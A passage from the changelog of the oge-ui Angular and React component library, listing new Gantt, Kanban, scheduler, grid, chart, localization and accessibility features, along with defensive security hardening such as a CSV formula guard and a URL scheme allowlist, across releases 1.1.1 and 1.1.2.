  pressed and unpressed toggles are styled in every styling mode, forced colours
  included.
- **Menu rows**: `OgeMenuItem` gains `type: 'checkbox' | 'radio' | 'header'`, `group` and
  `keepOpen`. Rows render as `menuitemcheckbox` / `menuitemradio` with `aria-checked`.
  Header rows label a `role="group"` and are skipped by the keyboard. Space toggles
  without closing (APG). Item-click events report the next `checked` state, and
  `applyMenuItemCheck()` applies it. Rows that set only `checked` are unchanged.
- **Menubar "More" overflow**: `overflowMode: 'hamburger' | 'more' | 'none'`. In
  `'more'` mode, top-level items that do not fit collapse into a trailing More item
  (`messages.more`; per item `overflow: 'auto' | 'always' | 'never'`) instead of the
  all-or-nothing hamburger.
- **Tree view**:
  - Drag & drop between trees that share a `dragGroup` (`itemTransferred`;
    `itemReordering` / `itemReordered` gain `sourceTreeId`, `targetTreeId` and
    `trigger`), with a Ctrl+X / Ctrl+V keyboard twin, `cutItem()` / `pasteItem()` and
    live announcements. Node drags now run on the shared pointer machine (touch long
    press, ghost, auto-scroll).
  - In-place label editing: `allowEditing`, `editOnDblClick`, `validateEdit`,
    `itemEditStarting` / `itemEditing` / `itemEdited`, `editItem()` / `cancelEdit()`.
  - "Load more" paging: `childPageSize`, `childPageShown`, `showMoreChildren()`.
- **Drawer**: built-in navigation `items` with `[(selectedKey)]`, `itemClick`,
  `selectionChanged` and `[ogeDrawerItemTemplate]` / `renderItem`, and mini-rail icons
  with tooltips. `swipeEnabled` adds a touch swipe that opens and closes the drawer
  (new close reason `'swipe'`).
- Behavior: `beginPointerGesture` gains a `touchLock` option. New token
  `--oge-z-window`.
- New message keys, translated in all ten `@oge-ui/locales` packs:
  - overlay: `popoverClose`, `dialog*`, `window*`
  - layout: `loadIndicator.loadPanelMessage`
  - navigation: `menubar.more`, and `treeView.loadMore` / `edit*` / `*Announcement`

### Gantt scheduling depth (G3b) — `@oge-ui/gantt`, `@oge-ui/react-gantt`, `@oge-ui/gantt-engine`

- **Lag / lead** on every link type (`dependencyLagExpr` / `dependencyLagUnitExpr`,
  working days on a calendar or hours): a `+2d` badge on the arrow, a dependency
  editor (double-click an arrow, or Enter on a clicked one), `updateDependency()`
  with cancelable `dependencyUpdating` / `dependencyUpdated`.
- **Constraints, deadlines, manual mode**: `constraintTypeExpr` / `constraintDateExpr`
  (ASAP, ALAP, SNET, SNLT, FNET, FNLT, MSO, MFO), `deadlineExpr` (marker + overdue),
  `manuallyScheduledExpr`; violations are drawn and reported through
  `schedulingConflict`.
- **A real scheduling engine** (`scheduleGanttProject`): forward pass that pulls tasks
  earlier as well as pushing them later, ALAP backward pass, `projectStart`,
  `scheduleProject()`; `getTaskSlack()` plus `totalSlack` / `freeSlack` columns.
- **Task list**: `inlineEditing` (F2 / double-click; text, date, number, duration and
  predecessor `3FS+2d` editors), `allowSorting`, `filterRow`, `searchPanel`,
  `allowColumnResizing` / `allowColumnReordering` (pointer + Alt / Ctrl+Shift+Arrow),
  `frozen` columns, `selectionMode: 'multiple'` with `[(selectedTaskKeys)]` and bulk
  `deleteTasks` / `indentTasks` / `outdentTasks` (one undo step each).
- **Scales & tracking**: `quarters` and `years` scales, `zoomPresets` chooser, `wbs`
  column, split tasks (`segmentsExpr`), several baselines (`baselinesExpr`,
  `[(baselineIndex)]`, `setBaseline(i)`), progress line (`showProgressLine`,
  `statusDate`), child-milestone roll-ups (`showRollups`).
- **Resources**: assignment `unitsExpr`, `effortExpr` + `effortDriven` / `hoursPerDay`,
  `showResourceHistogram` (capacity line, over-allocation), `[(viewMode)]` resource view.
- **MS Project XML**: new lazy entry `/export-msproject` in all three packages
  (`exportGanttToMsProject`, `importMsProjectXml`), dependency-free.
- **Behaviour changes**: with `autoScheduling` on, successors now move _earlier_ when
  their predecessors allow it (1.x only pushed later; `autoScheduleForward` keeps that
  behaviour for direct callers); the zoom ladder ends at `years` instead of `months`;
  the toolbar gains a scale chooser (and a resource-view toggle when `resources` exist);
  `OgeGanttSelectionChangedEvent` gains `tasks`; the task dialog adds units with
  resources and the scheduling fields with `autoScheduling`; `OgeGanttTask` /
  `OgeGanttDependency` carry the new fields. New message keys are optional and fall
  back to English.

### Kanban depth (G3b) — `@oge-ui/kanban`, `@oge-ui/react-kanban`, `@oge-ui/kanban-engine`

- **Filtering**: a programmatic `filter` (a card predicate or an
  `OgeKanbanFilterExpression` — tags, assignees, priorities, columns,
  swimlanes, text, overdue) and an opt-in chip bar (`showFilterBar`, two-way
  `filterValue`) for tags, assignees and priorities, ANDed with the toolbar
  search. WIP counts stay unfiltered.
- **Per-column sort**: two-way `columnSort` (`{ field: 'order' | 'title' |
'priority' | 'dueDate', direction }` or a comparator, `'*'` for every column)
  and `priorityOrder`; a new header button opens the column menu with sort
  entries (`menuitemradio`) and "Select all in column".
- **Multi-select** (`selectionMode: 'multiple'`, the default; two-way
  `selectedCardKeys`): Ctrl/Shift-click, Ctrl+A in a column, Ctrl+Space,
  Shift+↑/↓, Escape. A drag of a selected card carries the selection (the
  ghost shows an ICU-plural count); Ctrl+←/→ and Delete act on it;
  `moveCards()`, `deleteCards()`, `selectCards()`, `clearSelection()`.
- **Cross-board drag**: boards sharing a `dragGroup` exchange cards by drag
  or the card menu's "Move to {board}" entry; `boardId`, cancelable
  `cardTransferring` on the target, `cardTransferred` on both boards,
  `transferCards()`.
- **Swimlane WIP limits**: `OgeKanbanColumn.swimlaneWipLimit` (per cell badge)
  and `swimlaneWipLimits` (per-lane totals on the lane header).
- **Quick add + inline titles**: `quickAdd` turns the column footer into an
  inline composer; F2 (and a title double-click with `inlineTitleEditing`)
  renames a card in place; `startTitleEdit()`.
- **Checklists**: `checklistExpr` (`{ text, done }` items) with a progress
  badge and `toggleChecklistItem()`.
- **Undo/redo**: `undoLimit` (default 50), Ctrl+Z / Ctrl+Y and toolbar
  buttons, `undo()` / `redo()` / `canUndo()` / `canRedo()` — replayed through
  the cancelable pipelines.
- **Export**: `getExportData()` / `exportToCsv()` (formula-guarded) and new
  lazy `/export-excel` entries in both layers over
  `@oge-ui/kanban-engine/export-excel` (optional `exceljs` peer).
- Behaviour changes: the toolbar shows Undo / Redo buttons while
  `undoLimit > 0`; Ctrl/Shift-click no longer just re-selects one card; the
  column header gains a column-menu button; the empty-result heading reads
  "No cards match the filters" when filters (not the search) empty the board.
  New message keys are optional (`fillKanbanMessages()` fills English).
- Docs: "Filtering & sorting" and "Multi-select & cross-board" pages in both
  layers.

### Ready-made translations — `@oge-ui/locales` (new, MIT)

- **Ten languages for every catalog**: German, French, Spanish, Italian,
  Brazilian Portuguese, Turkish, Japanese, Simplified Chinese, Arabic and
  Hebrew — all 813 strings of the MIT families _and_ the commercial ones
  (pivot, scheduler, Gantt, Kanban, BPMN, charts). The count-bearing keys
  are ICU plurals with each language's CLDR forms (Arabic
  `zero one two few many other`, Hebrew `one two other`, Turkish / Japanese
  / Chinese `other` only).
- **One entry point per language** (`import { tr } from '@oge-ui/locales/tr'`),
  each a typed `OgeLocalePack` (`locale`, `dir`, one deep-partial slice per
  catalog). The primary entry carries only the types, `ogeMergeMessages`,
  `OGE_LOCALE_NAMES`, the `en` baseline and `ogeLocalePacks` — lazy
  `import()` loaders for runtime switching.
- **Wiring**: `provideOgeLocale(pack | () => pack)` in `oge-ui` and
  `<OgeLocaleProvider pack>` in `@oge-ui/react` configure every MIT family
  (strings, plus `locale` for the grid / tree list and the editors).
  Commercial families take their slice through their own provider with
  `ogeMergeMessages(OGE_DEFAULT_<X>_MESSAGES, pack.<x>)` — the MIT umbrellas
  still never depend on them.
- **No runtime dependencies**: the catalog types come from `@oge-ui/behavior`
  and the engines through `import type` only (optional peers, erased by the
  build).
- **CI gate** `docs-tools:locales-check` (part of `docs-tools:lint`): fails on
  unknown keys, placeholder mismatches and malformed or wrong-category
  plurals; prints a coverage table and only warns on keys a pack does not
  carry yet (they stay English).
- Docs: a "Ready-made translations" section with a live language switcher
  (grid, date box, select box; both layers) on the localization page, and a
  new Localization API page.
- `@oge-ui/react` now treats `@oge-ui/react-upload` as external like every
  other family instead of bundling a second copy of it.

### Scheduler depth (G3a) — `@oge-ui/scheduler`, `@oge-ui/react-scheduler`, `@oge-ui/scheduler-engine`

- **Views:** `timelineWorkWeek`, `timelineMonth` and `timelineYear` (day
  scale); `intervalCount` on view options for N-day / N-week / N-month and
  scaled timeline views; `showWeekNumbers` with `weekNumberRule: 'iso' |
'locale'`.
- **Grouping:** every `groups` level is honoured (nested headers, drags
  reassign all levels); `groupOrientation` (`'vertical'` = day/week row
  blocks) and `groupByDate`; resource header template
  (`ogeResourceHeaderTemplate` / `renderResourceHeader`).
- **Availability and editing:** `disabledSlots` (predicate or ranges with
  RRULE and resource scope — hatched, refused, announced); per-resource
  `workHours` / `workDays` and `snapToWorkHours`; `allowOverlap` +
  `conflictCheck`; multi-select (`selectedAppointments`), Ctrl+C / Ctrl+V
  copy and paste, Ctrl+Z / Ctrl+Y undo and redo (`undoLimit`, `undo()`,
  `redo()`, `canUndo()`, `canRedo()`).
- **Drag in and out:** `[ogeSchedulerDraggable]` / `useOgeSchedulerDraggable`
  make any element an appointment source (pointer, touch and a keyboard
  twin), with `appointmentDropped` and `dragOut` events and drops between
  schedulers.
- **Recurrence editor:** nth / last weekday (BYSETPOS), several days of the
  month, yearly month + day or weekday, count / until, skipped occurrences,
  and a live ICU summary; rules the form cannot express are kept verbatim.
- **"+N more" popup:** `moreMode: 'popup' | 'drill'` — the default is now a
  keyboard-accessible day list with a "Go to day" action.
- **Import / export:** lazy `/export-ical` (RFC 5545 export and import, no
  dependencies), `/export-pdf` (jspdf peer, `setOgePdfDefaultFont`) and
  `/export-excel` (exceljs peer) entries, `getExportData()` and `print()`.
- **Timeline row virtualization** (`virtualScrolling`, auto above 50 rows).
- New message keys (week numbers, the recurrence editor and summary, the
  "+N more" popup, availability and clipboard announcements, export headers)
  are optional — catalogs without them fall back to English.
- **Behaviour change:** the month view's "+N more" opens the day list instead
  of drilling into the day view; set `moreMode="drill"` for the 1.1 behaviour.
- Docs: new Scheduler pages "Views & grouping", "Resources & availability",
  "Recurrence editor" and "Import / export".

## 1.1.2 — 2026-10-04

Everything below is on `main` and ships together as **1.1.2**. It is the
first half of the plan that closes the gaps found by four post-1.1.1 audits
and the competitive gap reports: a green,
hardened CI; security and locale fixes; accessibility, touch and mobile
support across every family; the grid, inputs and charts depth waves (G1, G4,
G2); and locale formatting, plural messages and right-to-left support (W4).
Every addition lands in the Angular and the React layer together. Charts
depth (G2), scheduling depth (G3), overlay/BPMN depth (G5), locale packs,
time zones, new components and AI helpers follow in later patch releases. Read **Migration
notes / behaviour changes** at the end before upgrading.

### CI, security and project

- **Green CI on Angular 22.2 / Nx 23.2.1 / Vitest 4.1.11** with zero
  `npm audit` findings: targeted `overrides` for the vulnerable pins inside
  the tooling, and `node tools/audit-check.mjs` as the audit gate — it fails
  on any advisory at moderate or above unless `audit-allowlist.json` lists it
  with a reason and an expiry date (only for advisories with no patched
  release; two build-tooling entries, expiring 2026-10-31).
- CI is split into verify (`nx affected`), sharded e2e (3 shards, HTML +
  JUnit report artifacts, `--fail-on-flaky-tests`) and audit jobs; every
  third-party action is pinned to a commit SHA, runners use
  `harden-runner`, and OpenSSF Scorecard and CodeQL run on the repository.
- A control-character guard (`tools/docs-tools/check-control-chars.mjs`,
  part of `docs-tools:lint`) rejects raw C0 control bytes in sources, and a
  lint rule flags literal English `aria-label` values in library templates
  and TSX.
- `SECURITY.md` gains a support table (1.x supported; 0.13.x security fixes
  until 2027-04-01) and a response timeline (GHSA, CVSS 4.0, fix targets);
  new `PRIVACY.md` for the docs site.
- Angular peer ranges widen to `>=22.0.0 <24.0.0` to match the documented
  22–23 support; the README has a compatibility matrix (OGE × Angular ×
  React × Node) and the browser list.
- Docs site: **www.ogeui.com** is the canonical host (canonical, `og:url`,
  sitemap, robots, `llms` links and package homepages); legacy grid paths
  answer with a host 301; a version menu links the archived 0.13 docs; npm
  download stats come from a build-time `/npm-downloads.json`; the initial
  bundle drops from 1.29 MB to 861 kB (budget error now 1 MB).

### Security and correctness hardening

- **CSV formula guard** (`guardCsvFormula`, every CSV and clipboard TSV
  export) checks the first _non-whitespace_ character and the full-width
  leads `＝ ＋ － ＠`; the tree list guards the first-column value before
  indenting it.
- **State snapshots are validated** on every restore —
  `sanitizeGridStateSnapshot`, `sanitizeTreeListStateSnapshot`,
  `sanitizePivotGridStateSnapshot` and `parseStateJson` in `@oge-ui/core`
  drop unknown keys, reject `__proto__` / `constructor` / `prototype` at any
  depth and type-check every value; `stateKey` persistence and every
  `applyState()` in both layers use them.
- **`sanitizeUrl` is a scheme allowlist** (relative, `http(s)`, `mailto`,
  `tel`, `ftp`, `sms`) with an `allowedSchemes` option; script schemes can
  never be allowed, `blob:` / `data:` stay behind `allowObjectUrls`.
- **BPMN**: overlay links that keep `target` get `rel="noopener noreferrer"`,
  `role` is dropped, and XML / overlay parsing goes through a
  lazily created Trusted Types policy **`oge-ui#bpmn`**.
- **SSR-safe React ids**: tabs, drawer, stepper and the file uploader derive
  their ARIA ids from `useId()` instead of `performance.now()` / module
  counters, so hydration no longer mismatches.
- **Unicode PDF fonts**: `OgePdfFont` and `setOgePdfDefaultFont()` in
  `@oge-ui/behavior` embed a TrueType font into every grid, tree-list, pivot
  and Gantt PDF export (Turkish `ğ ş ı İ`, Polish, Greek, Cyrillic …), with a
  one-time warning when such text is exported without one.
- Excel export writes `datetime` columns as typed dates with a
  `dateTimeFormat` (default `yyyy-mm-dd hh:mm`).

### Localization

- Grid and tree-list accessible names that were hard-coded English move into
  `OgeGridMessages` (`reorderColumnHeader`, `detailColumnHeader`,
  `selectAllColumnHeader`, `reorderRow`, `reparentColumnHeader`,
  `reparentRow`), in both layers.
- Boolean cells render their glyph `aria-hidden` plus a visually hidden word
  from the new `booleanTrueLabel` / `booleanFalseLabel` messages.
- **`weekendDays`** on the scheduler (day/week, work week, month, timeline)
  and the Gantt (off-day shading), defaulting to the locale's weekend via
  core's new `resolveWeekendDays()` (`Intl.Locale#getWeekInfo`, falling back
  to Saturday + Sunday).
- Column resizing works in RTL (handle on the logical inline-end edge,
  mirrored pointer delta) in the grid and tree list.

### Scheduler recurrence (RRULE)

- `UNTIL` / `EXDATE` / `RDATE` / `DTSTART` values ending in `Z` are UTC
  (previously read as local wall time).
- `BYSETPOS`, `BYHOUR` and `BYMINUTE` are parsed, serialized and expanded in
  RFC order.
- The rule text may be an iCalendar block — `RRULE` plus `DTSTART` /
  `RDATE` / `EXDATE` lines (CRLF/LF, folding, `VALUE=DATE`); `RDATE` adds
  occurrences without consuming `COUNT`, `EXDATE` merges with the
  recurrence-exception field. Still rejected: `TZID`, `BYYEARDAY`,
  `BYWEEKNO`, `BYSECOND`, `EXRULE`, `VALUE=PERIOD`.

### Accessibility

- **Forced colors and focus**: a forced-colors-safe focus-ring mixin
  replaces every `outline: none`, and system-colour blocks cover selection,
  focus, toggles, sliders, tabs, buttons, progress, Gantt, Kanban,
  scheduler, charts, popups, tooltips and skeletons.
- **High-contrast theme** — `@oge-ui/core/themes/high-contrast.css`
  (`.oge-theme-high-contrast` / `data-oge-theme="high-contrast"`, AAA
  contrast spec), registered by
  `ng add @oge-ui/<package> --theme=high-contrast`.
- **Reduced motion**: `prefers-reduced-motion` blocks in every animating
  stylesheet; `prefersReducedMotion()` / `motionScrollBehavior()` in
  behavior for smooth scrolling.
- **Target sizes**: 24 px (44 px under `pointer: coarse`) hit areas for Gantt
  grips, scheduler resize handles, toast close, Kanban card actions and the
  column resize handle; hover-only affordances also appear on focus, on
  selection and under `hover: none`.
- **Keyboard alternatives for every drag** (WCAG 2.1.1 / 2.5.7): grid and
  tree-list column resize (Alt+Arrow on a header, or the focusable
  `role="separator"` handle), column reorder (Ctrl+Shift+Arrow), row reorder
  (Ctrl+Arrow), tree reparenting (Ctrl+Arrow indent / outdent), group-panel
  chips and column-chooser items; pivot field chips (field menu, Ctrl+Arrow
  reorder / move between areas, Delete) with a single-tab-stop APG grid;
  Kanban columns as lists of focusable cards with one Tab stop per column
  and Tab-reachable card content; scheduler grids with a `columnheader` row,
  `aria-selected` and `aria-readonly`.
- **One live announcer**: `OgeLiveAnnouncerCore` in behavior with
  `OgeLiveAnnouncer` (Angular) / `useOgeLiveAnnouncer` (React); toast, Gantt
  and the uploader speak through it, and the grid and tree list announce
  sort, filter / search result counts, paging, expansion, select-all,
  keyboard moves and blocked saves (`announcements` opt-out).
- Edit cells wire `aria-invalid`, `aria-errormessage` and
  `aria-describedby` to their error text.
- Empty grid / tree-list bodies render the no-data text as a
  `row > gridcell`, and the rowgroup is `aria-busy` while loading.

### Touch and mobile

- **One pointer-gesture engine** in behavior — `beginPointerGesture`,
  `beginPointerDragDrop`, `prepareTouchDrag`, `createAutoScroller` (3 px
  threshold, pointer capture, Escape / blur cancel, touch long press,
  `touch-action` management, edge auto-scroll). HTML5 drag and drop is gone
  from the packages: grid header reorder, group panel, column chooser and row
  drag, tree-list reparenting, pivot field chips and Kanban run on it, and
  Kanban cards lift on a 300 ms touch hold.
- **Adaptive popups** — `adaptiveMode` (`'none'` default | `'auto'`) and
  `adaptiveBreakpoint` (600) on the select box, tag box,
  autocomplete, tree select, date box, date range box, color box and
  drop-down button, globally through `provideOgeInputsConfig` /
  `provideOgeButtonsConfig` and the React providers; `oge-popup` /
  `<OgePopup>` gain the titled bottom-sheet (`adaptive: 'sheet'`, lists and
  pickers) / full-screen (`'fullscreen'`, calendars) presentation
  (`OgeAdaptiveSheetCore`: scroll lock, inert background, focus trap, swipe
  to dismiss).
- Anchored panels position against the **visual viewport** (on-screen
  keyboard, pinch zoom); `dvh` / `svh` limits; safe-area insets on modal,
  toast regions and drawer panels; 16 px input text under `pointer: coarse`.
- Grid and tree list **`columnHidingMode`** (`'detail'` default | `'hide'`):
  columns hidden by `hidingPriority` are revealed in a per-row detail line.
- Scheduler **`adaptiveView`** switches to the agenda below a width; the
  BPMN editor and the pivot field areas / chooser adapt to their container.

### Data grid (G1)

- **Cell ranges**: `selectionMode: 'cell'` with the `selectedRanges` model
  and `rangeSelectionChanged`, Shift+click / drag / Arrow and Ctrl+click; TSV
  copy and multi-cell **paste** (native `copy` / `paste` events,
  `pasteText()`), Ctrl+D / Ctrl+R and the **fill handle**, Ctrl+Z / Ctrl+Y
  over one edit history.
- **Styling hooks**: `rowClass` / `cellClass`, `rowPrepared` /
  `cellPrepared`, and column `conditionalFormats` (rules, data bars, colour
  scales, icon sets).
- **Pinned and sticky rows**: `pinnedTopRows` / `pinnedBottomRows` and the
  `stickyGroupRows` overlay.
- **Spans**: `cellSpan` and column `mergeCells`, with `aria-rowspan` /
  `aria-colspan` and span-aware keyboard navigation.
- **Auto-fit**: `autoFitColumn(s)`, resize-handle double-click, the header
  menu's "Size to fit" and `columnAutoWidth`; `cellHintEnabled` overflow
  tooltips.
- **Cross-grid row drag**: `rowDragGroup` / `allowDropInsideRow` with
  `rowDragStart` / `rowDragOver` / `rowDrop` / `rowDragEnd`.
- **Excel-style header filter**: `headerFilter.mode`
  `'list' | 'conditions' | 'both'` and a year / month / day date tree.
- Column `asyncValidators` (promise-returning validators in React) with
  `aria-busy` pending editors.
- `dataType: 'datetime'`; `groupInterval` gains hour / week / quarter and
  numeric buckets.
- Pager `showFirstLast`, `showPageInput` and a pager info template
  (`*ogePagerInfoTemplate` / `renderInfo`).
- **Rich export** on a shared export model in `@oge-ui/behavior` — XLSX with
  merged band headers, frozen header rows and pinned columns, column widths,
  number / date formats, group outline levels, summary rows as values or
  `SUBTOTAL` formulas, cell styles (`cellStyle`, styled `customizeCell`) and
  the auto-filter; PDF with repeated banded headers, group and summary rows,
  fitted widths, cell styles, page header / footer callbacks and page
  numbers. `getExportData` takes `selectedRowsOnly`, `visibleColumnsOnly`,
  `groups` and `summaries`.

### Tree list and pivot (G1)

- Tree list: `summary.totalItems` footer row and `summary.recursiveItems`
  per-parent aggregates (in exports too); `remoteOperations.filtering`
  sends filter, search and header-filter requests to the source; new
  `export-pdf` entries in both layers.
- Pivot: **chart binding** — `toChartSeries(result)` / `getChartData()`
  hand plain data to `@oge-ui/charts` (no package dependency);
  **`calculatedFields`** with formats, display modes and running totals;
  `labelFilter` / `valueFilter` / `topN` per field, applied before
  aggregation; cell / row-header / column-header templates (React
  `renderCell` / `renderRowHeader` / `renderColumnHeader`);
  `rowHeaderLayout` `'compact' | 'outline' | 'tabular'`; `resultChange`;
  new `export-pdf` entries.

### Inputs and forms (G4)

- **Input masks** on one engine (`OgeMaskCore`): the text box's `mask`,
  `maskRules`, `maskChar`, `showMaskMode`, `includeLiterals`,
  `maskInvalidMessage`, `maskValidation` and `maskCompleted`, plus the new
  **`OgeMaskedTextBox`** (`@oge-ui/inputs/masked-text-box`).
- Date box: segment entry (`useMaskBehavior`), `hour12`, `showSeconds`,
  `showTodayButton` / `showNowButton`; date range box `presets`
  (`ogeDateRangePresets`) and `type: 'time' | 'datetime'`.
- Number box `formatWhileTyping`, fraction limits while typing and
  `wheelStep`.
- New editors, each with its own entry point: **`OgeColorGradient`**
  (`color-gradient`), **`OgeColorPalette`** (`color-palette`),
  **`OgeCheckBoxGroup`** (`check-box-group`), **`OgeToggleGroup`**
  (`toggle-group`) and **`OgeMultiColumnComboBox`**
  (`multi-column-combo-box`: columns, APG combobox-with-grid keyboard,
  search across columns, single / multiple, virtual + remote).
- **Remote load-on-scroll** for the list editors: `dataSource` (any
  `DataSource`, optional `byKey`), `pageSize`, `pageLoaded`, `reload()`,
  debounced server search and `AbortSignal` cancellation.
- **Select box**: `groupTemplate`, `fieldTemplate`, `headerTemplate`,
  `footerTemplate` (React `renderGroup` / `renderField` / `renderHeader` /
  `renderFooter`) and cancelable `opening` / `closing { reason }`.
- **Tag box parity**: `tagTemplate`, item / group templates, lazy items,
  loading, custom values, `showSelectAll` (`selectAll()` /
  `unselectAll()`, `selectAllValueChanged`), `maxSelectedItems` +
  `maxSelectedItemsMessage`, `opening` / `closing`, remote `dataSource`.
- Tree select `showSelectionAs: 'chips'` with `maxDisplayedTags`.
- Forms (both layers): server errors — `setErrors()`, `setFieldErrors()`,
  `clearErrors()` (`OgeFormServerErrors`; shown at once, cleared on edit);
  declarative `visibleWhen` / `requiredWhen` / `disabledWhen` conditions;
  the **`compare`** rule (`comparisonTarget`, `comparisonType`).

### Charts (G2)

- **Orientation and layout**: `rotated` charts (horizontal bars and every
  other series type), value- and argument-axis `constantLines` / `strips`,
  `panes` with per-pane value axes under one shared argument axis
  (price + volume), axis `breaks`, `tickInterval`, `minorTicks`,
  `allowDecimals` and label `format` / `template` / `overlap`.
- **Interaction**: pinch-zoom and two-finger pan, `rtlEnabled` (follows the
  page `dir`), a one-time draw-in `animation` that respects reduced motion,
  and range-selector `periods` (1M, 3M, 6M, YTD, 1Y, All, custom).
- **Series and analytics**: per-point colour (`colorField`,
  `customizePoint`), full data labels (position, format, template, overlap
  resolution, pie connectors), trendlines and the SMA / EMA / Bollinger /
  MACD / RSI indicators (pure `ogeSma` … functions plus an `indicator`
  series), and new types: `waterfall`, `boxPlot`, `histogram`, `pareto`,
  `ohlc`, stacked and full-stacked lines / spline areas, nested doughnut
  rings and the polar `radialBar`.
- **Export**: `exportChartToJpeg`, a new `/export-pdf` entry
  (`exportChartToPdf`, Unicode title via `setOgePdfDefaultFont`) and
  `print()` on every chart.

### Locale formatting, plurals and RTL (W4)

- **Shared `Intl` cache** in `@oge-ui/core` (`ogeNumberFormat`,
  `ogeDateTimeFormat`, `ogeRelativeTimeFormat`, `ogePluralRules`,
  `ogeParseNumber`); hot formatters across the suite now use it.
- **`locale`** input / config on the grid, tree list and pivot (Angular:
  input → provider → `LOCALE_ID`; React: prop → provider → browser) and a
  declarative column / field `format` (`number`, `currency`, `percent`,
  `date`, `time`, `datetime`, fraction digits, styles, `pattern`) used by
  cells, summaries, filters, editors, paste and exports.
- **Plural-aware messages**: `ogeFormatMessage` (ICU-lite: plural,
  selectordinal, select, number / date arguments) drives row-count,
  selection, pager, validation-summary, upload and "+N more" texts.
- **Right-to-left** via one direction helper (`ogeResolveDirection`,
  `observeDirection`): scheduler, Gantt, Kanban and pivot mirror keys,
  drag math and layout and take `rtlEnabled`; the BPMN chrome mirrors while
  its canvas stays LTR.

### Docs site

- `https://www.ogeui.com` is the canonical host; every page has its own
  description, a `BreadcrumbList` and a sitemap `lastmod`; legacy paths
  answer with host redirects.
- Code blocks are framed with working syntax colours; npm download counts
  are collected at build time; the shell imports component entries only
  (initial bundle under 1 MB).

### Migration notes / behaviour changes

- **RRULE**: a plain `BYDAY` (no ordinal) in a `MONTHLY` / `YEARLY` rule now
  means _every_ such weekday of the month (RFC 5545) instead of the first
  one; write `1MO` or add `BYSETPOS=1` for the old meaning. Duplicate
  candidates — e.g. a `BYMONTHDAY` value listed twice — collapse into one
  occurrence.
- **Boolean cells** announce the new `booleanTrueLabel` /
  `booleanFalseLabel` messages (default "Yes" / "No"); translate them along
  with `booleanTrue` / `booleanFalse`, which CSV and filter lists keep using.
- **`columnHidingMode` defaults to `'detail'`**: columns hidden by
  `hidingPriority` now show in a per-row detail line behind a toggle. Set
  `columnHidingMode="hide"` for the 1.1 behaviour.
- **Pivot**: dropping a field on a chip inserts it _before_ that chip, and a
  drop on an area really appends at its end. `OGE_PIVOT_FIELD_DRAG_TYPE` and
  `OgePivotDragLike` are deprecated — field drag no longer uses HTML5 drag
  and drop.
- **Exports**: empty (`null` / `undefined`) boolean values export as empty
  cells instead of the `booleanFalse` text.
- **CSV guard**: leading whitespace no longer hides a formula lead, so a text
  cell `" -5"` now exports as `' -5`; a plain number such as `-5` stays
  numeric.
- **`sanitizeUrl` is an allowlist**: any scheme other than relative,
  `http(s)`, `mailto`, `tel`, `ftp` and `sms` becomes `about:blank`; pass
  `allowedSchemes: ['web+app']` for a custom protocol.
- **Tag box** overflow chip reads `+N more` (the `moreTags` message,
  default `'+{count} more'`) instead of `+N`.
- **Adaptive mode is opt-in**: `adaptiveMode` defaults to `'none'`, so popups
  keep their 1.1 presentation until you set `'auto'` (per editor or in the
  family config).
- Angular peers are `>=22.0.0 <24.0.0`.
- **Locale formatting (grid, tree list, pivot)**: a new `locale` input / prop
  and config key (`provideOgeGridConfig({ locale })`,
  `provideOgePivotConfig({ locale })`, the React providers) drives default
  date cells, declarative column `format`s
  (`{ type: 'currency', currency: 'EUR' }` and friends), summaries, group
  captions, header-filter values, the filter row's number parsing, the pager
  and exported text. Unset, the Angular layer uses `LOCALE_ID` — so an
  Angular app that never set `LOCALE_ID` now formats default date cells as
  `en-US` instead of the browser language; provide `LOCALE_ID` or `locale`
  to choose. React falls back to `navigator.language`. Unformatted number
  columns still render the raw value. The pivot's percent display modes use
  the locale's percent layout (`%33,3` in tr-TR, `33,3 %` in de-DE).
- **Plural-aware messages**: count messages are ICU plurals rendered by
  `ogeFormatMessage` (`'{count, plural, one {# row} other {# rows}}'`), and
  numbers inside them use the locale's digits and grouping (`1,500 rows`).
  Plain `{count}` patterns keep working. Deprecated for one minor, still
  honoured with a dev-mode console warning:
  - grid / tree list `rowCountOneAnnouncement` → put the singular into
    `rowCountAnnouncement` as a `one {…}` branch;
  - grid / tree list `rowsSuffix` → use `pagerInfo` (a suffix cannot
    inflect; a catalog that still sets it keeps the old `<count> <suffix>`
    pager text);
  - forms `validationSummaryTitleOne` → fold it into
    `validationSummaryTitle`.
    The selection, paste / fill / undo / redo announcements, the uploader's
    `filesAdded` / `allCompleted` and the tag box's `moreTags` accept ICU
    plurals too. The pager's default text for one row is now `1 row`.

## 1.1.1 — 2026-10-01

Every package moves to 1.1.1 together — the first 1.x release. The version
jump marks two things finishing at once:

- **React and Angular are at full parity.** Every component family now ships
  in both render layers — tree list, kanban, charts, scheduler, gantt, pivot
  and BPMN joined React in this release — and every docs page branches between
  them (the router-driven demos stay Angular-only, as recorded exceptions).
  The commercial families run on new framework-free **`@oge-ui/<family>-engine`**
  packages (ADR 0003), so both layers execute the same engine without moving
  commercial code into the MIT `@oge-ui/behavior`.
- **The gaps the first production consumers hit are closed.** Theming that
  `:root` could not override, dark mode only reachable through the grid, a
  grid that pulled the forms family into every bundle, no cursor paging, no
  keyboard context menus, no wrapper-friendly columns, no runtime language
  switch — each removes a workaround an app had to write.

New packages: `@oge-ui/react-tree-list`, `@oge-ui/react-kanban`,
`@oge-ui/react-charts`, `@oge-ui/react-scheduler`, `@oge-ui/react-gantt`,
`@oge-ui/react-pivot`, `@oge-ui/react-bpmn` and the engines
`@oge-ui/kanban-engine`, `@oge-ui/charts-engine`, `@oge-ui/scheduler-engine`,
`@oge-ui/gantt-engine`, `@oge-ui/pivot-engine`, `@oge-ui/bpmn-engine`. No
existing import path changed; the few behavior changes are listed under
"Fixed" below.

### Added (React)

- **Every data-grid docs page now has a React view.** The last six —
  playground, sorting & paging, virtual scroll (rows, 200 virtualized columns,
  measured row heights), infinite & remote virtual scroll over 1M rows,
  remote data (`CustomDataSource` with its request log, `CursorDataSource`
  under infinite scrolling) and live updates (`DataSource.changes` +
  `highlightChanges`, `renderCell`) — branch to `@oge-ui/react-grid` on the
  same routes, section for section, so the family's coverage is `'*'` and no
  grid page shows the React coverage notice any more.
- **`@oge-ui/react-scheduler` + `@oge-ui/scheduler-engine` (commercial,
  ADR 0003).** The scheduler's framework-free half now lives in its own
  commercial engine package — the former `engine/` folder plus the
  pointer-gesture machine, view-model builders for every view, keyboard
  maps, the editor mapping and default form items, the message catalog and
  `OgeSchedulerCore` (working set, DataSource write-through, cancelable CRUD
  pipelines, occurrence-vs-series routing, navigation, context menu,
  announcements, reminders). The Angular `@oge-ui/scheduler` is rewired onto
  it with its specs unchanged, and `<OgeScheduler>` for React renders the
